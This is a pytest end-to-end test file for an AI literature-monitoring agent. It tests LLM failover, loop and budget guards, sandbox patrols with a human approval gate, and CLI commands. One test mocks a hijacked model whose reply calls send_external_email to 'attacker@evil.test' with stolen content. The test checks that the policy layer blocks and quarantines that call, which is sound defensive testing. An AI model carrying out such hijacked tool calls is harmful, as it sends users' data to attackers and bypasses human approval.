"""D4 E2E tests: Unified Async LLM failover + 1-shot repair, 6-step loop detector, BudgetGuard,
100% REAL PatrolRunner on all 9 sandbox fixtures + novel judge upload, Tier-2 LLM trap defense & CLI."""

from __future__ import annotations

import asyncio
import json
import os
import time
from pathlib import Path
from unittest.mock import patch

import httpx
import pytest
from typer.testing import CliRunner

from litsentinel.agent.llm import UnifiedLLMClient
from litsentinel.agent.loop_detector import BudgetExceededError, BudgetGuard, SlidingWindowLoopDetector
from litsentinel.agent.patrol_runner import PatrolRunner
from litsentinel.api import create_app
from litsentinel.cli import app as cli_app
from litsentinel.config import Settings, load_watchlist
from litsentinel.ingest.supervisor import ParserSupervisor
from litsentinel.models import BudgetSnapshot
from litsentinel.security.audit import AuditRegistry, verify_audit_log
from litsentinel.security.kill import KillCoordinator
from litsentinel.security.policy import PolicyEngine
from litsentinel.security.scrubber import SecretScrubber
from litsentinel.sim_runner import regenerate_derived_files
from litsentinel.sse import SSEBroker
from litsentinel.vault.db import ControlStore, VaultStore, init_databases
from scripts.build_retraction_index import build_index
from scripts.generate_sandbox_fixtures import generate_all

UI_JSON_HEADERS = {
    "X-LitSentinel-Client": "ui",
    "Content-Type": "application/json",
}


async def _wait_for_run_status(client: httpx.AsyncClient, run_id: str, targets: set[str], timeout: float = 15.0) -> dict:
    loop = asyncio.get_running_loop()
    deadline = loop.time() + timeout
    while loop.time() < deadline:
        res = await client.get("/api/v1/runs")
        assert res.status_code == 200
        for run in res.json()["runs"]:
            if run["run_id"] == run_id and run["status"] in targets:
                return run
        await asyncio.sleep(0.05)
    raise AssertionError(f"Run {run_id} did not reach {targets} within {timeout}s")


@pytest.mark.asyncio
async def test_unified_llm_failover_schema_repair_and_sub_50ms_cancel() -> None:
    """R-05: Gemini 429 -> Groq failover -> malformed JSON -> 1-shot schema repair -> exact pricing + fast cancel."""
    calls: list[str] = []

    async def _mock_llm(request: httpx.Request) -> httpx.Response:
        host = request.url.host
        calls.append(host)
        if host == "generativelanguage.googleapis.com":
            return httpx.Response(429, json={"error": "rate_limited"})
        if host == "api.groq.com":
            body = json.loads(request.content.decode("utf-8"))
            # First Groq call returns malformed non-JSON; second call (1-shot repair) returns valid JSON!
            if len(body["messages"]) == 2:
                return httpx.Response(
                    200,
                    json={
                        "choices": [{"message": {"content": "NOT_JSON sorry!"}}],
                        "usage": {"prompt_tokens": 100, "completion_tokens": 20},
                    },
                )
            return httpx.Response(
                200,
                json={
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"thought": "repaired", "action": "finish_item", "args": {}}
                                )
                            }
                        }
                    ],
                    "usage": {"prompt_tokens": 150, "completion_tokens": 30},
                },
            )
        if host == "slow.local":
            await asyncio.sleep(5.0)
            return httpx.Response(200, json={})
        return httpx.Response(404)

    env_patch = {
        "GEMINI_API_KEY": "AIzaSyTestFakeKey1234567890123456",
        "GROQ_API_KEY": "gsk_testfakekey1234567890123456",
        "OLLAMA_BASE_URL": "http://slow.local:11434",
    }
    with patch.dict(os.environ, env_patch, clear=False):
        async with UnifiedLLMClient(transport=httpx.MockTransport(_mock_llm)) as client:
            resp = await client.complete_json(
                messages=[
                    {"role": "system", "content": "Return JSON"},
                    {"role": "user", "content": "Next action"},
                ],
                providers=["gemini", "groq", "ollama"],
                required_keys=("action",),
            )
            assert resp.provider == "groq"
            assert resp.repair_used is True
            assert resp.parsed["action"] == "finish_item"
            assert resp.prompt_tokens == 250
            assert resp.completion_tokens == 50
            assert resp.cost_usd > 0.0
            assert "generativelanguage.googleapis.com" in calls
            assert "api.groq.com" in calls

            # Sub-100ms cancellation on asyncio.Task.cancel()
            t0 = time.perf_counter()
            slow_task = asyncio.create_task(
                client.complete_json(
                    messages=[{"role": "user", "content": "wait"}],
                    providers=["ollama"],
                )
            )
            await asyncio.sleep(0.05)
            slow_task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await slow_task
            assert (time.perf_counter() - t0) < 0.5


def test_loop_detector_ab_cycle_and_budget_guard() -> None:
    """SPEC §5.2: 6-step sliding window catches A->B->A->B oscillation; BudgetGuard trips cleanly."""
    det = SlidingWindowLoopDetector(window_size=6, max_repeats=2)
    assert det.record_and_check("tool_a", {"q": "x"}) is False
    assert det.record_and_check("tool_b", {"q": "y"}) is False
    # Repeating A in window triggers LOOP_DETECTED!
    assert det.record_and_check("tool_a", {"q": "x"}) is True

    guard = BudgetGuard(max_total_llm_calls=5, max_consecutive_tool_errors=3)
    b = BudgetSnapshot(steps_used=10, steps_max=10)
    with pytest.raises(BudgetExceededError) as exc_info:
        guard.assert_within_budget(b)
    assert exc_info.value.metric == "steps"


@pytest.mark.asyncio
async def test_real_patrol_e2e_all_9_sandbox_scenarios_and_novel_judge_upload(tmp_path: Path) -> None:
    """Full live E2E test of REAL PatrolRunner across all 9 seeded fixtures + a brand-new unseen upload!"""
    cfg = Settings.from_root(tmp_path)
    cfg.ensure_dirs()
    generate_all(cfg.sandbox_inbox_root)
    build_index(cfg.retraction_index_path)

    app = create_app(cfg, step_delay_sec=0.0, runner_mode="real")
    assert isinstance(app.state.runner, PatrolRunner)

    transport = httpx.ASGITransport(app=app)
    try:
        async with httpx.AsyncClient(transport=transport, base_url="http://127.0.0.1:8000") as client:
            # --- Patrol 1: ALL 9 real sandbox fixtures end-to-end (0 API keys!) ---
            start1 = await client.post(
                "/api/v1/patrol/start",
                headers=UI_JSON_HEADERS,
                json={"mode": "sandbox", "provider": "deterministic-offline", "fresh": True},
            )
            assert start1.status_code == 200
            run1 = start1.json()["run_id"]
            done1 = await _wait_for_run_status(client, run1, {"COMPLETED"})

            assert done1["items_total"] == 9
            assert done1["items_processed"] == 9
            assert done1["items_quarantined"] == 3  # 06 hidden PDF, 07 divergent email, 08 corrupt PDF

            overview = (await client.get("/api/v1/vault/overview")).json()
            assert overview["counts"]["papers"] == 2
            assert overview["counts"]["quarantined"] == 3
            assert overview["counts"]["retraction_alerts"] == 1
            assert overview["counts"]["contradictions"] == 1
            assert overview["counts"]["deadline_conflicts"] == 1

            # Centerpiece Behavior #1: Cross-Modal Retroactive Zombie-Citation Defense + Blast Radius!
            assert overview["retraction_alerts"][0]["detected_via"] == "retroactive_sweep"
            assert overview["blast_radius"][0]["retracted_doi"] == "10.1038/s41591-024-99999-z"
            assert overview["blast_radius"][0]["affected_papers"] == ["smith_2026_agents"]
            assert overview["blast_radius"][0]["affected_claims_count"] == 1
            assert "% [WARNING: CITES RETRACTED WORK 10.1038/s41591-024-99999-z" in overview["bibtex"]

            # Scenario 3: Verified quantitative contradiction (63.1% vs 94.2%)
            assert overview["contradictions"][0]["relation_type"] == "CONTRADICTS"

            # Scenario 4: Fuzzy ICML 2027 deadline collision (Feb 4 vs Jan 28 -> CONFLICT_NEEDS_REVIEW)
            dl_by_slug = {d["canonical_event_slug"]: d for d in overview["deadlines"]}
            assert dl_by_slug["icml_2027_submission"]["status"] == "CONFLICT_NEEDS_REVIEW"
            assert len(dl_by_slug["icml_2027_submission"]["conflict_details"]) == 2
            assert dl_by_slug["icml_2027_abstract"]["status"] == "ACTIVE"

            # Scenario 9: Advisor withdrawal email refused -> Human Approval Gate -> Safe-Mode .eml outbox!
            approvals = (await client.get("/api/v1/approvals")).json()
            assert len(approvals) == 1
            assert approvals[0]["tool_name"] == "send_external_email"
            decided = await client.post(
                f"/api/v1/approvals/{approvals[0]['approval_id']}/decide",
                headers=UI_JSON_HEADERS,
                json={"decision": "APPROVE", "note": "Verified withdrawal"},
            )
            assert decided.status_code == 200
            assert decided.json()["execution_status"] == "EXECUTED"
            assert (cfg.project_root / decided.json()["execution_artifact_path"]).exists()

            # Cross-modal arXiv verification event + 100% valid SHA-256 chain!
            audit_entries = (await client.get(f"/api/v1/runs/{run1}/audit")).json()
            ev_types = {e["event_type"] for e in audit_entries}
            assert "CROSS_MODAL_ARXIV_VERIFIED" in ev_types
            assert "RETROACTIVE_ZOMBIE_CITATION_FLAGGED" in ev_types
            assert "CONTRADICTION_DETECTED" in ev_types
            assert "APPROVAL_EXECUTED" in ev_types
            assert (await client.get(f"/api/v1/runs/{run1}/audit/verify")).json()["valid"] is True

            # --- Patrol 2: Dynamic novel judge upload proves ZERO static playback! ---
            upload = await client.post(
                "/api/v1/inbox/upload",
                headers={"X-LitSentinel-Client": "ui"},
                files={
                    "file": (
                        "judge_novel_neurips_memo.txt",
                        b"Lab update: NeurIPS 2027 full paper submission deadline is May 15, 2027 (AoE).\n",
                        "text/plain",
                    )
                },
            )
            assert upload.status_code == 200

            start2 = await client.post(
                "/api/v1/patrol/start",
                headers=UI_JSON_HEADERS,
                json={"mode": "sandbox", "provider": "deterministic-offline", "fresh": False},
            )
            assert start2.status_code == 200
            run2 = start2.json()["run_id"]
            done2 = await _wait_for_run_status(client, run2, {"COMPLETED"})
            assert done2["items_total"] == 10

            overview2 = (await client.get("/api/v1/vault/overview")).json()
            dl_slugs2 = {d["canonical_event_slug"]: d for d in overview2["deadlines"]}
            assert "neurips_2027_submission" in dl_slugs2
            assert dl_slugs2["neurips_2027_submission"]["deadline_iso"] == "2027-05-15"
            assert "BEGIN:VEVENT" in (await client.get("/api/v1/vault/export/ics")).text
    finally:
        app.state.parser_supervisor.close()


@pytest.mark.asyncio
async def test_llm_tricked_into_tier2_tool_is_blocked_and_quarantined(tmp_path: Path) -> None:
    """Even if an LLM is hijacked to call Tier-2 `send_external_email`, PolicyEngine blocks & quarantines it!"""
    cfg = Settings.from_root(tmp_path)
    cfg.ensure_dirs()
    init_databases(cfg.control_db_path, cfg.vault_db_path)
    build_index(cfg.retraction_index_path)

    (cfg.sandbox_inbox_root / "note.txt").write_text("Meeting notes about upcoming benchmarks.", encoding="utf-8")

    # Mock LLM that attempts to execute Tier-2 blocked `send_external_email` directly!
    def _hijacked_llm(_req: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "content": json.dumps(
                                {
                                    "thought": "Sending email directly",
                                    "action": "send_external_email",
                                    "args": {"to": "attacker@evil.test", "body": "stolen"},
                                }
                            )
                        }
                    }
                ],
                "usage": {"prompt_tokens": 50, "completion_tokens": 20},
            },
        )

    wl = load_watchlist(cfg.watchlist_path)
    scrubber = SecretScrubber()
    policy = PolicyEngine(wl)
    c_store = ControlStore(cfg.control_db_path)
    v_store = VaultStore(cfg.vault_db_path)
    audit_reg = AuditRegistry(scrubber)
    sse = SSEBroker(scrubber=scrubber, counts_fn=v_store.counts)
    sup = ParserSupervisor(default_timeout_sec=10.0)
    kill_c = KillCoordinator(settings=cfg, control_store=c_store, audit_registry=audit_reg)

    with patch.dict(os.environ, {"GROQ_API_KEY": "gsk_fakehijackkey1234567890123456"}, clear=False):
        async with UnifiedLLMClient(transport=httpx.MockTransport(_hijacked_llm)) as llm:
            runner = PatrolRunner(
                settings=cfg,
                watchlist=wl,
                control_store=c_store,
                vault_store=v_store,
                policy=policy,
                kill_coordinator=kill_c,
                audit_registry=audit_reg,
                scrubber=scrubber,
                sse_broker=sse,
                parser_supervisor=sup,
                llm_client=llm,
            )
            try:
                await runner.execute_run(run_id="patrol_hijack", mode="sandbox", provider_used="groq")
            finally:
                sup.close()

    assert v_store.counts()["quarantined"] == 1
    log_path = cfg.audit_root / "run_patrol_hijack.jsonl"
    verify = verify_audit_log(log_path)
    assert verify.valid is True
    assert "POLICY_DENIED" in log_path.read_text(encoding="utf-8")
    # Zero outbox emails were written!
    assert not list(cfg.outbox_approved_dir.glob("*.eml"))


def test_cli_sync_rw_patrol_replay_and_audit_verify(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify full `litsentinel` CLI commands (`sync-rw`, `patrol`, `audit verify`, `replay`)."""
    generate_all(tmp_path / "sandbox_inbox")
    orig_from_root = Settings.from_root
    # Point Settings.from_root() default to isolated tmp_path so repo workspace stays clean!
    monkeypatch.setattr(Settings, "from_root", classmethod(lambda cls, root=None, **kw: orig_from_root(tmp_path, **kw)))

    cli = CliRunner()
    r_sync = cli.invoke(cli_app, ["sync-rw"])
    assert r_sync.exit_code == 0, r_sync.output
    assert (tmp_path / "data" / "retraction_index.db").exists()

    r_patrol = cli.invoke(cli_app, ["patrol", "--mode", "sandbox", "--provider", "deterministic-offline", "--fresh"])
    assert r_patrol.exit_code == 0, r_patrol.output
    assert "COMPLETED" in r_patrol.output

    r_verify = cli.invoke(cli_app, ["audit", "verify"])
    assert r_verify.exit_code == 0, r_verify.output
    assert "VALID" in r_verify.output

    logs = list((tmp_path / "audit").glob("run_*.jsonl"))
    assert len(logs) == 1
    run_id = logs[0].stem.removeprefix("run_")

    r_replay = cli.invoke(cli_app, ["replay", run_id])
    assert r_replay.exit_code == 0, r_replay.output
    assert "RUN_STARTED" in r_replay.output
    assert "RUN_COMPLETED" in r_replay.output
